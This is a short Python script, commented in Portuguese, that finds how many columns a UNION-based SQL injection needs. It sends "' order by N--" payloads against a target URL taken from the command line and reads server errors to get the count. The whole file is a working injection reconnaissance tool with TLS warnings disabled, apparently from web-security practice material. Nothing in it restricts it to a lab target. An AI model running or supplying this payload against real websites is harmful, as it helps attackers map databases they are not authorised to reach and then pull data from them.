import sys, requests, urllib3

#Script para saber quantas colunas o union retorna

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

def exploit_sql_number(url):
    for i in range(1,10):
        payload = "' order by %s--" %i
        resp = requests.get(url+payload)
        response = resp.text

        if "Internal Server Error" in response:
            return i - 1
        i = i+1
    return False

if __name__ == "__main__":
    try:
        url = sys.argv[1]
    except IndexError:
        print("[!]Use %s <url>" % sys.argv[0])
        sys.exit(-1)

    print("[!] Descobrindo numero de colunas")
    colunas = exploit_sql_number(url)

    if colunas:
        print("[+] O numero de colunas: %s" %colunas)
    else:
        print("[-]SQLInjection: Nao foi possivel realizar a injecao de SQL")